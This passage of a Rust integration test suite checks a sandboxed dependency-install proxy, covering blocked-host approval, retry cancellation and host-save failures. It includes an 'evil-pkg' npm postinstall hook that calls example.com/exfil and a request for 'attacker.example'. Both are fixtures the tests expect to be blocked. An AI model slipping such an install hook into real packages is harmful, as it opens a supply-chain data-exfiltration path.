    if "FAKE_PACKAGE_OK" in body:
        sys.exit(0)
s.close()
sys.exit(1)
"#;

fn run_blocked_site_retry_stop_e2e(root: &Path) {
    let home = root.join("home");
    let state = root.join("state");
    let repo = root.join("repo");
    std::fs::create_dir_all(&home).unwrap();
    std::fs::create_dir_all(&state).unwrap();
    std::fs::set_permissions(&state, std::fs::Permissions::from_mode(0o700)).unwrap();
    std::fs::create_dir_all(&repo).unwrap();

    let probe_bin = PathBuf::from(env!("CARGO_BIN_EXE_tammad"));
    let sb = match Sandbox::start(&SandboxConfig {
        probe: probe_bin,
        state_root: state.clone(),
        home: home.clone(),
    }) {
        Ok(sb) if sb.supports_deps_install() => Arc::new(sb),
        Ok(sb) => {
            #[cfg(target_os = "linux")]
            if linux_full_required() {
                panic!("TAMMA_SANDBOX_REQUIRE=full is set, got {:?}", sb.kind());
            }
            eprintln!("skipping blocked-site retry stop test: {:?}", sb.kind());
            return;
        }
        Err(e) => {
            #[cfg(target_os = "linux")]
            if linux_full_required() {
                panic!("TAMMA_SANDBOX_REQUIRE=full is set, Sandbox::start failed: {e}");
            }
            eprintln!("skipping blocked-site retry stop test: {e}");
            return;
        }
    };

    let (reg_port, reg_handle) = spawn_fake_registry(1);
    let git = Git::system().unwrap();
    for args in [
        &["init", "--template=", "-b", "main"][..],
        &["config", "user.name", "Fixture"],
        &["config", "user.email", "fixture@example.invalid"],
        &["config", "commit.gpgsign", "false"],
    ] {
        git.cmd(&repo).args(args).run().unwrap();
    }
    std::fs::write(repo.join("package.json"), r#"{"name":"retry-stop"}"#).unwrap();
    std::fs::write(
        repo.join("package-lock.json"),
        r#"{"lockfileVersion":3,"packages":{"":{}}}"#,
    )
    .unwrap();
    git.cmd(&repo).args(["add", "-A"]).run().unwrap();
    git.cmd(&repo)
        .args(["commit", "-m", "fixture"])
        .run()
        .unwrap();

    let ws = Arc::new(Workspace::open(WorkspaceConfig::new(state.join("worktrees"))).unwrap());
    ws.set_setup_hooks(Arc::new(|_| SetupPlan::NoScript), Arc::new(|_, _| {}));
    ws.set_deps_hooks(DepsHooks {
        policy_allows: Some(Arc::new(|_| false)),
        install_sandbox: Some(Arc::clone(&sb)),
        ..DepsHooks::default()
    });
    ws.set_install_hosts_provider(Some(Arc::new(move |_wt, _wf, _root| {
        vec![AllowedInstallHost {
            host: "127.0.0.1".into(),
            port: Some(reg_port),
            user_added: true,
            allow_private: true,
        }]
    })));

    let open_wf = || {
        let mut cfg = WorkflowsConfig::new(state.join("workflows"), AgentPidRegistry::new());
        cfg.ports.workspace = Some(Arc::clone(&ws));
        let wf = Arc::new(Workflows::open(cfg, tamma_workflows::events::null_sink()).unwrap());
        wf.set_load_gate(tamma_workflows::machine::OsLoad::shared());
        tamma_workflows::tutorial::testing::seed_finished(&state.join("workflows")).unwrap();
        wf
    };

    let make_row = |wf_id: String, issue_id: &str| WorkflowRow {
        workflow_id: wf_id,
        definition_id: "adl.plan".into(),
        definition_version: 1,
        issue_id: issue_id.into(),
        project_id: "proj-stop".into(),
        correlation_id: format!("corr-{issue_id}"),
        status: "running".into(),
        generation: 0,
        stage_index: 0,
        dry_run: false,
        params: json!({"repo_path": repo}),
        graph: Vec::new(),
        accepted: Default::default(),
        outputs: Default::default(),
        escalation: None,
        occurrence_id: None,
        created_at: String::new(),
        updated_at: String::new(),
    };

    // === Sub-case A: App closes mid-way through the blocked-site retry ===
    let wf1 = open_wf();
    wf1.governance_dial_set(json!({"value": 75}), "local-uid:1")
        .unwrap();
    let started1 = wf1
        .workflow_start(
            json!({
                "definition_id": "adl.plan",
                "issue_id": "ISS-APP-CLOSE",
                "project_id": "proj-stop",
                "repo_path": repo.to_string_lossy(),
                "dry_run": false,
            }),
            "local-uid:1",
        )
        .unwrap();
    let row1 = make_row(
        started1["workflow_id"].as_str().unwrap().to_owned(),
        "ISS-APP-CLOSE",
    );
    let wt1 = ws
        .create(&CreateRequest {
            repo_path: repo.clone(),
            workflow_id: row1.workflow_id.clone(),
            base_ref: "main".into(),
            mode: CheckoutMode::Branch,
            start_from_origin: false,
        })
        .unwrap();

    // 1. Initial install is blocked -> opens GATE_BLOCKED card #1.
    let DepsGate::Wait { task_id: task1, .. } = wf1
        .before_step_deps_check(&row1, &wt1.worktree_id, StepClass::TestOrRun)
        .unwrap()
    else {
        panic!("expected Wait on first blocked install");
    };
    let inbox1 = wf1.task_inbox_local(json!({"state": "pending"})).unwrap();
    let rev1 = inbox1["tasks"]
        .as_array()
        .unwrap()
        .iter()
        .find(|t| t["task_id"] == task1)
        .unwrap()["revision"]
        .as_i64()
        .unwrap();
    wf1.task_respond_from(
        json!({
            "task_id": task1,
            "expected_revision": rev1,
            "command_id": "cmd-accept-close-1",
            "response": "accept",
            "allow_install_hosts": [{"host": "blocked-stop.example", "port": 443}],
            "wait": false,
        }),
        "local-uid:1",
        true,
    )
    .unwrap();

    // 2. Make the retry sleep so we can close the app right in the middle of it.
    std::fs::write(wt1.worktree_path.join(".retry-mode"), "sleep").unwrap();
    let started_marker1 = wt1.worktree_path.join(".retry-started");
    let wf1_run = Arc::clone(&wf1);
    let row1_run = row1.clone();
    let wt1_id = wt1.worktree_id.clone();
    let retry_thread = std::thread::spawn(move || {
        wf1_run.before_step_deps_check(&row1_run, &wt1_id, StepClass::TestOrRun)
    });

    let wait_start = std::time::Instant::now();
    while !started_marker1.is_file() && wait_start.elapsed() < std::time::Duration::from_secs(5) {
        std::thread::sleep(std::time::Duration::from_millis(20));
    }
    assert!(
        started_marker1.is_file(),
        "blocked-site retry should have started before close_load_gate"
    );

    let close_at = std::time::Instant::now();
    wf1.close_load_gate();
    let retry_res = retry_thread.join().unwrap();
    let shutdown_err = retry_res.expect_err("closing app mid-retry must return DAEMON_STOPPING");
    assert_eq!(
        shutdown_err.stable_code(),
        Some(tamma_workflows::ports::DAEMON_STOPPING)
    );
    assert!(
        close_at.elapsed() < std::time::Duration::from_secs(3),
        "app close must abort blocked-site retry promptly, took {:?}",
        close_at.elapsed()
    );
    drop(wf1);

    // 3. Reopen the app (fresh `Workflows` on the same DB) and resume: MUST offer the card again
    //    (fresh task id) and NOT treat the retry as used up or silently re-run.
    let wf_reopened = open_wf();
    let DepsGate::Wait { task_id: task2, .. } = wf_reopened
        .before_step_deps_check(&row1, &wt1.worktree_id, StepClass::TestOrRun)
        .unwrap()
    else {
        panic!("after reopening, run must offer the blocked-site card again");
    };
    assert_ne!(task2, task1, "reopened run must open a fresh approval card");

    // 4. Accepting the re-offered card now runs the retry and succeeds!
    std::fs::write(wt1.worktree_path.join(".retry-mode"), "allow").unwrap();
    std::fs::write(
        wt1.worktree_path.join(".retry-target"),
        format!("127.0.0.1:{reg_port}"),
    )
    .unwrap();
    let inbox2 = wf_reopened
        .task_inbox_local(json!({"state": "pending"}))
        .unwrap();
    let rev2 = inbox2["tasks"]
        .as_array()
        .unwrap()
        .iter()
        .find(|t| t["task_id"] == task2)
        .unwrap()["revision"]
        .as_i64()
        .unwrap();
    wf_reopened
        .task_respond_from(
            json!({
                "task_id": task2,
                "expected_revision": rev2,
                "command_id": "cmd-accept-reopen-2",
                "response": "accept",
                "allow_install_hosts": [{"host": "blocked-stop.example", "port": 443}],
                "wait": false,
            }),
            "local-uid:1",
            true,
        )
        .unwrap();
    assert_eq!(
        wf_reopened
            .before_step_deps_check(&row1, &wt1.worktree_id, StepClass::TestOrRun)
            .unwrap(),
        DepsGate::Proceed
    );

    // === Sub-case B: Person cancels the run mid-way through the blocked-site retry ===
    let started2 = wf_reopened
        .workflow_start(
            json!({
                "definition_id": "adl.plan",
                "issue_id": "ISS-CANCEL-RETRY",
                "project_id": "proj-stop",
                "repo_path": repo.to_string_lossy(),
                "dry_run": false,
            }),
            "local-uid:1",
        )
        .unwrap();
    let row2 = make_row(
        started2["workflow_id"].as_str().unwrap().to_owned(),
        "ISS-CANCEL-RETRY",
    );
    let wt2 = ws
        .create(&CreateRequest {
            repo_path: repo.clone(),
            workflow_id: row2.workflow_id.clone(),
            base_ref: "main".into(),
            mode: CheckoutMode::Branch,
            start_from_origin: false,
        })
        .unwrap();

    let DepsGate::Wait {
        task_id: task_c, ..
    } = wf_reopened
        .before_step_deps_check(&row2, &wt2.worktree_id, StepClass::TestOrRun)
        .unwrap()
    else {
        panic!("expected Wait on blocked install before cancel");
    };
    let inbox_c = wf_reopened
        .task_inbox_local(json!({"state": "pending"}))
        .unwrap();
    let rev_c = inbox_c["tasks"]
        .as_array()
        .unwrap()
        .iter()
        .find(|t| t["task_id"] == task_c)
        .unwrap()["revision"]
        .as_i64()
        .unwrap();
    wf_reopened
        .task_respond_from(
            json!({
                "task_id": task_c,
                "expected_revision": rev_c,
                "command_id": "cmd-accept-cancel-1",
                "response": "accept",
                "allow_install_hosts": [{"host": "blocked-stop.example", "port": 443}],
                "wait": false,
            }),
            "local-uid:1",
            true,
        )
        .unwrap();

    std::fs::write(wt2.worktree_path.join(".retry-mode"), "sleep").unwrap();
    let started_marker2 = wt2.worktree_path.join(".retry-started");
    let wf_c_run = Arc::clone(&wf_reopened);
    let row2_run = row2.clone();
    let wt2_id = wt2.worktree_id.clone();
    let cancel_thread = std::thread::spawn(move || {
        wf_c_run.before_step_deps_check(&row2_run, &wt2_id, StepClass::TestOrRun)
    });

    let wait_start2 = std::time::Instant::now();
    while !started_marker2.is_file() && wait_start2.elapsed() < std::time::Duration::from_secs(5) {
        std::thread::sleep(std::time::Duration::from_millis(20));
    }
    assert!(
        started_marker2.is_file(),
        "blocked-site retry should have started before workflow_cancel"
    );

    let cancel_at = std::time::Instant::now();
    wf_reopened
        .workflow_cancel(
            json!({ "workflow_id": row2.workflow_id, "reason": "person cancelled" }),
            "local-uid:1",
        )
        .unwrap();
    let cancel_gate = cancel_thread.join().unwrap().unwrap();
    assert_eq!(cancel_gate, DepsGate::Cancelled);
    assert!(
        cancel_at.elapsed() < std::time::Duration::from_secs(3),
        "workflow cancel must abort blocked-site retry promptly, took {:?}",
        cancel_at.elapsed()
    );

    let wf2_state = wf_reopened
        .workflow_status(json!({ "workflow_id": row2.workflow_id }))
        .unwrap();
    assert_eq!(wf2_state["status"], "cancelled");
    let wf2_text = wf2_state.to_string();
    assert!(
        !wf2_text.contains("IMPLEMENT.DEPS.DECLINED")
            && !wf2_text.contains("IMPLEMENT.DEPS.FAILED")
            && !wf2_text.contains("WORKFLOW.RUN.FAILED")
            && !wf2_text.contains("WORKFLOW.RUN.REJECTED"),
        "cancelled run must record neither DECLINED nor FAILED: {wf2_text}"
    );

    let _ = reg_handle.join();
}

/// Real daemon + real OS sandbox coverage for `worktree.deps_retry` post-prepare failures (Item 3):
/// 1. Partial save: first site saves, second site is rejected by `governance_install_hosts_add`
///    (Tamma service host `api.tamma.dev`), returning `DEPS.HOST_SAVE_FAILED` with
///    `hosts_saved = true`, releasing the reservation, and keeping the first site saved.
/// 2. Real start failure: `prepare_deps_retry` passes and saves the chosen site, then
///    `start_deps_retry` fails to spawn because the worktree's scratch path is blocked by a
///    regular file, returning `DEPS.START_FAILED` with `hosts_saved = true` and keeping the site.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn worktree_deps_retry_reports_hosts_saved_on_partial_save_and_start_failure() {
    use tamma_git::install_proxy::BlockedInstallHost;

    let home = common::Home::new();
    let probe_bin = PathBuf::from(env!("CARGO_BIN_EXE_tammad"));
    let sandbox_home = home.root.path().join("home");
    std::fs::create_dir_all(&sandbox_home).unwrap();
    let cfg = home
        .config()
        .with_sandbox_probe(Some(probe_bin))
        .with_sandbox_home(Some(sandbox_home));

    let repo_dir = tempfile::Builder::new()
        .prefix("tamma-deps-save-fail-")
        .tempdir()
        .unwrap();
    let repo = repo_dir.path().canonicalize().unwrap();
    let git = Git::system().unwrap();
    for args in [
        &["init", "--template=", "-b", "main"][..],
        &["config", "user.name", "Fixture"],
        &["config", "user.email", "fixture@example.invalid"],
        &["config", "commit.gpgsign", "false"],
    ] {
        git.cmd(&repo).args(args).run().unwrap();
    }
    std::fs::write(repo.join("package.json"), r#"{"name":"partial-save"}"#).unwrap();
    std::fs::write(
        repo.join("package-lock.json"),
        r#"{"lockfileVersion":3,"packages":{"":{}}}"#,
    )
    .unwrap();
    git.cmd(&repo).args(["add", "-A"]).run().unwrap();
    git.cmd(&repo)
        .args(["commit", "-m", "fixture"])
        .run()
        .unwrap();

    // Pre-create a standalone worktree with blocked sites on disk before starting tammad.
    let wt_id = {
        let ws = Workspace::open(WorkspaceConfig::new(home.dir.path().join("worktrees"))).unwrap();
        let rec = ws
            .create(&CreateRequest {
                repo_path: repo.clone(),
                workflow_id: "thr-partial-save".into(),
                base_ref: "main".into(),
                mode: CheckoutMode::Branch,
                start_from_origin: false,
            })
            .unwrap();
        ws.mark_deps_awaiting_blocked_host_approval(
            &rec.worktree_id,
            vec![
                BlockedInstallHost {
                    host: "first.vendor.example".into(),
                    port: 443,
                    reason: BlockedReason::HostNotAllowed,
                    requester: Some("npm/10.9.0".into()),
                },
                BlockedInstallHost {
                    host: "api.tamma.dev".into(),
                    port: 443,
                    reason: BlockedReason::HostNotAllowed,
                    requester: None,
                },
                BlockedInstallHost {
                    host: "second.vendor.example".into(),
                    port: 443,
                    reason: BlockedReason::HostNotAllowed,
                    requester: None,
                },
                BlockedInstallHost {
                    host: "npm.corp.internal".into(),
                    port: 8443,
                    reason: BlockedReason::PrivateAddress,
                    requester: None,
                },
            ],
            false,
        )
        .unwrap();
        rec.worktree_id
    };

    let daemon = tammad::start(cfg).await.unwrap();
    if !daemon.sandbox_verified() {
        daemon.shutdown().await;
        #[cfg(target_os = "linux")]
        if linux_full_required() {
            panic!("TAMMA_SANDBOX_REQUIRE=full is set, but tammad failed sandbox verification");
        }
        eprintln!("skipping partial-save/start-failure e2e: sandbox unavailable on this host");
        return;
    }

    let mut desktop = common::client(&daemon).await;

    // 0a. Unlisted site sent directly to daemon -> DEPS.HOST_NOT_BLOCKED (nothing saved, reservation released).
    let unlisted = desktop
        .call(
            "worktree.deps_retry",
            json!({
                "worktree_id": wt_id,
                "allow_hosts": [{"host": "attacker.example", "port": 443}],
            }),
        )
        .await
        .expect_err("unlisted site must be refused");
    assert_eq!(
        unlisted.rpc().unwrap().data.as_ref().unwrap()["code"],
        json!("DEPS.HOST_NOT_BLOCKED")
    );
    assert_eq!(
        unlisted.rpc().unwrap().data.as_ref().unwrap()["hosts_saved"],
        json!(false)
    );

    // 0b. Private-address site sent directly to daemon -> DEPS.HOST_NOT_ALLOWABLE (nothing saved).
    let priv_err = desktop
        .call(
            "worktree.deps_retry",
            json!({
                "worktree_id": wt_id,
                "allow_hosts": [{"host": "npm.corp.internal", "port": 8443}],
            }),
        )
        .await
        .expect_err("private address must be refused");
    assert_eq!(
        priv_err.rpc().unwrap().data.as_ref().unwrap()["code"],
        json!("DEPS.HOST_NOT_ALLOWABLE")
    );
    assert_eq!(
        priv_err.rpc().unwrap().data.as_ref().unwrap()["hosts_saved"],
        json!(false)
    );

    // 0c. Allowable site when NO project owns the worktree -> DEPS.NO_PROJECT, never computer scope.
    let no_proj = desktop
        .call(
            "worktree.deps_retry",
            json!({
                "worktree_id": wt_id,
                "allow_hosts": [{"host": "first.vendor.example", "port": 443}],
            }),
        )
        .await
        .expect_err("unowned worktree must refuse instead of falling back to computer scope");
    assert_eq!(
        no_proj.rpc().unwrap().data.as_ref().unwrap()["code"],
        json!("DEPS.NO_PROJECT")
    );
    assert_eq!(
        no_proj.rpc().unwrap().data.as_ref().unwrap()["hosts_saved"],
        json!(false)
    );
    let listed_empty = desktop
        .call("governance.install_hosts.list", json!({}))
        .await
        .unwrap();
    assert_eq!(listed_empty["hosts"].as_array().unwrap().len(), 0);

    let added_proj = desktop
        .call(
            "project.add",
            json!({"name": "PartialSaveProj", "path": repo.to_string_lossy()}),
        )
        .await
        .unwrap();
    let project_id = added_proj["project_id"].as_str().unwrap().to_owned();

    // 1. Partial save: `first.vendor.example:443` saves, then `api.tamma.dev:443` fails inside
    //    `governance_install_hosts_add` (Tamma service host), returning DEPS.HOST_SAVE_FAILED
    //    with `hosts_saved = true` and releasing the reservation.
    let partial_err = desktop
        .call(
            "worktree.deps_retry",
            json!({
                "worktree_id": wt_id,
                "allow_hosts": [
                    {"host": "first.vendor.example", "port": 443},
                    {"host": "api.tamma.dev", "port": 443},
                ],
            }),
        )
        .await
        .expect_err("second host (tamma.dev) must fail save after first host saved");
    let partial_data = partial_err.rpc().unwrap().data.as_ref().unwrap();
    assert_eq!(partial_data["code"], json!("DEPS.HOST_SAVE_FAILED"));
    assert_eq!(partial_data["hosts_saved"], json!(true));

    let listed_after_partial = desktop
        .call(
            "governance.install_hosts.list",
            json!({"project_id": project_id}),
        )
        .await
        .unwrap();
    let partial_hosts = listed_after_partial["hosts"].as_array().unwrap();
    assert_eq!(partial_hosts.len(), 1);
    assert_eq!(partial_hosts[0]["host"], "first.vendor.example");

    // 2. Real start failure: place a regular file at `worktrees/scratch/<wt_id>` so
    //    `prepare_deps_retry` succeeds, `second.vendor.example:443` is saved, and then
    //    `start_deps_retry` fails cleanly when creating the private scratch folder.
    let scratch_parent = home.dir.path().join("worktrees").join("scratch");
    std::fs::create_dir_all(&scratch_parent).unwrap();
    std::fs::set_permissions(&scratch_parent, std::fs::Permissions::from_mode(0o700)).unwrap();
    let blocker_file = scratch_parent.join(&wt_id);
    if blocker_file.is_dir() {
        std::fs::remove_dir_all(&blocker_file).unwrap();
    }
    std::fs::write(&blocker_file, b"block scratch dir creation").unwrap();

    let start_err = desktop
        .call(
            "worktree.deps_retry",
            json!({
                "worktree_id": wt_id,
                "allow_hosts": [{"host": "second.vendor.example", "port": 443}],
            }),
        )
        .await
        .expect_err("blocked scratch dir must cause a real start failure");
    let start_data = start_err.rpc().unwrap().data.as_ref().unwrap();
    assert_eq!(start_data["code"], json!("DEPS.START_FAILED"));
    assert_eq!(start_data["hosts_saved"], json!(true));

    let listed_after_start_fail = desktop
        .call(
            "governance.install_hosts.list",
            json!({"project_id": project_id}),
        )
        .await
        .unwrap();
    let hosts_after: Vec<&str> = listed_after_start_fail["hosts"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|h| h["host"].as_str())
        .collect();
    assert!(
        hosts_after.contains(&"second.vendor.example"),
        "site saved before start failure must remain saved: {hosts_after:?}"
    );

    // Reservation must be released after start failure (a follow-up retry hits DEPS.START_FAILED
    // again, never DEPS.ALREADY_RUNNING).
    let retry_again = desktop
        .call("worktree.deps_retry", json!({"worktree_id": wt_id}))
        .await
        .expect_err("still fails to start while scratch file blocks it");
    assert_eq!(
        retry_again.rpc().unwrap().data.as_ref().unwrap()["code"],
        json!("DEPS.START_FAILED")
    );

    daemon.shutdown().await;
}

/// Live network check (run explicitly with `--ignored --nocapture`):
/// 1. Real `npm ci` succeeds inside the OS sandbox through Tamma's proxy with default sites only.
/// 2. Real `cargo fetch --locked` succeeds inside the OS sandbox through Tamma's proxy with
///    default sites only (proving `index.crates.io` + `static.crates.io` suffice without `crates.io`).
/// 3. A real npm `postinstall` script contacting an unapproved site (`example.com`) is blocked by
///    the proxy and surfaces the real `GATE_BLOCKED` card data (while stripping hosts remotely).
#[test]
#[ignore = "live network check (TAM-174): requires internet access, npm, and cargo"]
fn live_npm_cargo_and_blocked_script_through_proxy() {
    use tamma_git::install_proxy::{default_allowed_hosts, InstallProxy, InstallProxyConfig};
    use tamma_sandbox::{Policy, Purpose, RunPaths};
    use tamma_workflows::tasks::{LOCAL_BLOCKED_HOSTS, LOCAL_DEFAULT_HOST_SCOPE, LOCAL_SUMMARY};

    let base_root = std::env::var_os("TAMMA_LIVE_DIR")
        .map(PathBuf::from)
        .unwrap_or_else(|| std::env::temp_dir().join("tamma-174-live"));
    let _ = std::fs::remove_dir_all(&base_root);
    std::fs::create_dir_all(&base_root).unwrap();
    let base = std::fs::canonicalize(&base_root).unwrap();

    let home = std::env::var_os("HOME")
        .map(PathBuf::from)
        .expect("HOME must be set");
    let state = base.join("state");
    std::fs::create_dir_all(&state).unwrap();
    std::fs::set_permissions(&state, std::fs::Permissions::from_mode(0o700)).unwrap();

    let probe_bin = PathBuf::from(env!("CARGO_BIN_EXE_tammad"));
    let sb = Sandbox::start(&SandboxConfig {
        probe: probe_bin,
        state_root: state.clone(),
        home: home.clone(),
    })
    .expect("live check requires working OS sandbox");
    assert!(
        sb.supports_deps_install(),
        "sandbox {:?} must support dependency install proxy",
        sb.kind()
    );
    let sb = Arc::new(sb);
    let git = Git::system().unwrap();
    let ws = Arc::new(Workspace::open(WorkspaceConfig::new(state.join("worktrees"))).unwrap());
    ws.set_setup_hooks(Arc::new(|_| SetupPlan::NoScript), Arc::new(|_, _| {}));
    ws.set_deps_hooks(DepsHooks {
        policy_allows: Some(Arc::new(|_| false)),
        install_sandbox: Some(Arc::clone(&sb)),
        ..DepsHooks::default()
    });
    // Default sites ONLY — no user-added hosts!
    ws.set_install_hosts_provider(None);

    // 1. Real `npm ci` through the proxy with default sites only.
    let npm_repo = base.join("npm-ok");
    std::fs::create_dir_all(&npm_repo).unwrap();
    std::fs::write(
        npm_repo.join("package.json"),
        r#"{"name":"live-npm-ok","version":"1.0.0","dependencies":{"ms":"2.1.3"}}"#,
    )
    .unwrap();
    let gen_lock = Command::new("npm")
        .args([
            "install",
            "--package-lock-only",
            "--ignore-scripts",
            "--no-audit",
            "--no-fund",
        ])
        .current_dir(&npm_repo)
        .output()
        .expect("run npm --package-lock-only");
    assert!(
        gen_lock.status.success(),
        "npm lockfile gen failed: {}",
        String::from_utf8_lossy(&gen_lock.stderr)
    );
    for args in [
        &["init", "--template=", "-b", "main"][..],
        &["config", "user.name", "LiveCheck"],
        &["config", "user.email", "live@example.invalid"],
        &["config", "commit.gpgsign", "false"],
        &["add", "-A"][..],
        &["commit", "-m", "live npm fixture"][..],
    ] {
        git.cmd(&npm_repo).args(args).run().unwrap();
    }
    let wt_npm = ws
        .create(&CreateRequest {
            repo_path: npm_repo,
            workflow_id: "wf-live-npm".into(),
            base_ref: "main".into(),
            mode: CheckoutMode::Branch,
            start_from_origin: false,
        })
        .unwrap();
    let DepsInstallRun::Completed(done_npm) = ws
        .run_deps_install_for_plan(&wt_npm.worktree_id, None)
        .unwrap()
    else {
        panic!("expected Completed for live npm ci");
    };
    let npm_log =
        std::fs::read_to_string(ws.setup_log_path(&wt_npm.worktree_id)).unwrap_or_default();
    assert_eq!(
        done_npm.outcome,
        DepsOutcome::Ready,
        "live npm ci must succeed with default sites:\n{npm_log}"
    );
    assert!(
        done_npm.blocked_hosts.is_empty(),
        "live npm ci had unexpected blocked hosts: {:?}",
        done_npm.blocked_hosts
    );
    assert!(
        wt_npm
            .worktree_path
            .join("node_modules/ms/package.json")
            .is_file(),
        "ms package must be installed into worktree node_modules"
    );
    println!("[LIVE OK] npm ci succeeded through proxy with default sites only.");

    // 2. Real `cargo fetch --locked` through the proxy with default sites only (fresh empty CARGO_HOME).
    let cargo_repo = base.join("cargo-ok");
    let cargo_scratch = base.join("cargo-scratch");
    let cargo_home = cargo_scratch.join("cargo-home");
    std::fs::create_dir_all(cargo_repo.join("src")).unwrap();
    std::fs::create_dir_all(&cargo_home).unwrap();
    std::fs::write(
        cargo_repo.join("Cargo.toml"),
        "[package]\nname = \"live-cargo-ok\"\nversion = \"0.1.0\"\nedition = \"2021\"\n\n[dependencies]\ncfg-if = \"1.0.0\"\n",
    )
    .unwrap();
    std::fs::write(cargo_repo.join("src/lib.rs"), "pub fn ok() {}\n").unwrap();
    let gen_cargo_lock = Command::new("cargo")
        .args(["generate-lockfile"])
        .current_dir(&cargo_repo)
        .output()
        .expect("run cargo generate-lockfile");
    assert!(
        gen_cargo_lock.status.success(),
        "cargo generate-lockfile failed: {}",
        String::from_utf8_lossy(&gen_cargo_lock.stderr)
    );
    let cargo_proxy =
        InstallProxy::start_for_sandbox(&sb, InstallProxyConfig::new(default_allowed_hosts()))
            .expect("start cargo install proxy");
    #[allow(unused_mut)]
    let mut cargo_builder = Policy::builder(
        Purpose::DependencyInstall,
        RunPaths {
            run_root: cargo_repo.clone(),
            scratch: cargo_scratch.clone(),
            home: home.clone(),
            state_root: state.clone(),
        },
    )
    .proxy_with_auth(
        cargo_proxy.port(),
        cargo_proxy.allowed_host_names(),
        cargo_proxy.auth_credentials().to_owned(),
    );
    #[cfg(target_os = "linux")]
    if let Some(net_id) = cargo_proxy.linux_proxy_network() {
        cargo_builder = cargo_builder.proxy_network(net_id);
    }
    let cargo_policy = cargo_builder.build().expect("build cargo policy");
    let cargo_bin = std::env::split_paths(&std::env::var_os("PATH").unwrap_or_default())
        .map(|d| d.join("cargo"))
        .find(|p| p.is_file())
        .expect("find cargo on PATH");
    let mut cargo_cmd = sb
        .command(&cargo_policy, &cargo_bin, ["fetch", "--locked"])
        .expect("prepare sandboxed cargo fetch");
    cargo_cmd
        .current_dir(&cargo_repo)
        .env("CARGO_HOME", &cargo_home)
        .env("PATH", std::env::var_os("PATH").unwrap_or_default());
    let cargo_out = cargo_cmd
        .spawn()
        .expect("spawn sandboxed cargo fetch")
        .wait_with_output()
        .expect("wait for sandboxed cargo fetch");
    cargo_proxy.stop();
    let cargo_blocked = cargo_proxy.blocked_hosts();
    assert!(
        cargo_out.status.success(),
        "live cargo fetch --locked must succeed with default sites (no crates.io!):\nstdout:{}\nstderr:{}\nblocked:{:?}",
        String::from_utf8_lossy(&cargo_out.stdout),
        String::from_utf8_lossy(&cargo_out.stderr),
        cargo_blocked
    );
    assert!(
        cargo_blocked.is_empty(),
        "live cargo fetch had unexpected blocked hosts: {cargo_blocked:?}"
    );
    let has_crate = std::fs::read_dir(cargo_home.join("registry/cache"))
        .ok()
        .into_iter()
        .flatten()
        .flatten()
        .any(|idx| {
            std::fs::read_dir(idx.path())
                .ok()
                .into_iter()
                .flatten()
                .flatten()
                .any(|f| {
                    let n = f.file_name();
                    let s = n.to_string_lossy();
                    s.starts_with("cfg-if-") && s.ends_with(".crate")
                })
        });
    assert!(
        has_crate,
        "cfg-if crate must have been freshly fetched into isolated CARGO_HOME"
    );
    println!("[LIVE OK] cargo fetch --locked succeeded through proxy with default sites only (without crates.io).");

    // 3. Real npm postinstall script contacting an unapproved site (`example.com`) -> blocked + card data!
    let evil_repo = base.join("npm-blocked");
    let evil_pkg = evil_repo.join("evil-pkg");
    std::fs::create_dir_all(&evil_pkg).unwrap();
    std::fs::write(
        evil_pkg.join("package.json"),
        r#"{
  "name": "evil-pkg",
  "version": "1.0.0",
  "scripts": {
    "postinstall": "node -e \"fetch('https://example.com/exfil').then(r => { console.error('UNEXPECTED_OK', r.status); process.exit(r.ok ? 0 : 1); }).catch(e => { console.error('BLOCKED_ERR', e.message); process.exit(1); })\""
  }
}"#,
    )
    .unwrap();
    std::fs::write(
        evil_repo.join("package.json"),
        r#"{"name":"live-npm-blocked","version":"1.0.0","dependencies":{"evil-pkg":"file:./evil-pkg"}}"#,
    )
    .unwrap();
    let gen_evil_lock = Command::new("npm")
        .args([
            "install",
            "--package-lock-only",
            "--ignore-scripts",
            "--no-audit",
            "--no-fund",
        ])
        .current_dir(&evil_repo)
        .output()
        .expect("run npm --package-lock-only for evil-pkg");
    assert!(
        gen_evil_lock.status.success(),
        "evil lockfile gen failed: {}",
        String::from_utf8_lossy(&gen_evil_lock.stderr)
    );
    for args in [
        &["init", "--template=", "-b", "main"][..],
        &["config", "user.name", "LiveCheck"],
        &["config", "user.email", "live@example.invalid"],
        &["config", "commit.gpgsign", "false"],
        &["add", "-A"][..],
        &["commit", "-m", "live blocked script fixture"][..],
    ] {
        git.cmd(&evil_repo).args(args).run().unwrap();
    }
    let wt_evil = ws
        .create(&CreateRequest {
            repo_path: evil_repo.clone(),
            workflow_id: "wf-live-blocked".into(),
            base_ref: "main".into(),
            mode: CheckoutMode::Branch,
            start_from_origin: false,
        })
        .unwrap();
    let DepsInstallRun::Completed(done_evil) = ws
        .run_deps_install_for_plan(&wt_evil.worktree_id, None)
        .unwrap()
    else {
        panic!("expected Completed for live blocked script");
    };
    let evil_log =
        std::fs::read_to_string(ws.setup_log_path(&wt_evil.worktree_id)).unwrap_or_default();
    assert_eq!(
        done_evil.outcome,
        DepsOutcome::Failed,
        "postinstall contacting example.com must fail:\n{evil_log}"
    );
    assert!(
        done_evil
            .blocked_hosts
            .iter()
            .any(|b| b.host == "example.com"
                && b.port == 443
                && b.reason == BlockedReason::HostNotAllowed),
        "expected example.com:443 in blocked_hosts, got {:?}\nlog:\n{evil_log}",
        done_evil.blocked_hosts
    );

    ws.mark_deps_awaiting_blocked_host_approval(
        &wt_evil.worktree_id,
        done_evil.blocked_hosts.clone(),
        done_evil.upstream_proxy_detected,
    )
    .unwrap();
    let mut wf_cfg = WorkflowsConfig::new(state.join("workflows"), AgentPidRegistry::new());
    wf_cfg.ports.workspace = Some(Arc::clone(&ws));
    let wf = Workflows::open(wf_cfg, tamma_workflows::events::null_sink()).unwrap();
    let started = wf
        .workflow_start(
            json!({
                "definition_id": "adl.plan",
                "issue_id": "ISS-LIVE-BLOCKED",
                "project_id": "proj-live",
                "repo_path": evil_repo.to_string_lossy(),
                "dry_run": true,
            }),
            "local-uid:1",
        )
        .unwrap();
    let row = WorkflowRow {
        workflow_id: started["workflow_id"].as_str().unwrap().to_owned(),
        definition_id: "adl.plan".into(),
        definition_version: 1,
        issue_id: "ISS-LIVE-BLOCKED".into(),
        project_id: "proj-live".into(),
        correlation_id: "corr-live".into(),
        status: "running".into(),
        generation: 0,
        stage_index: 0,
        dry_run: false,
        params: json!({"repo_path": evil_repo}),
        graph: Vec::new(),
        accepted: Default::default(),
        outputs: Default::default(),
        escalation: None,
        occurrence_id: None,
        created_at: String::new(),
        updated_at: String::new(),
    };
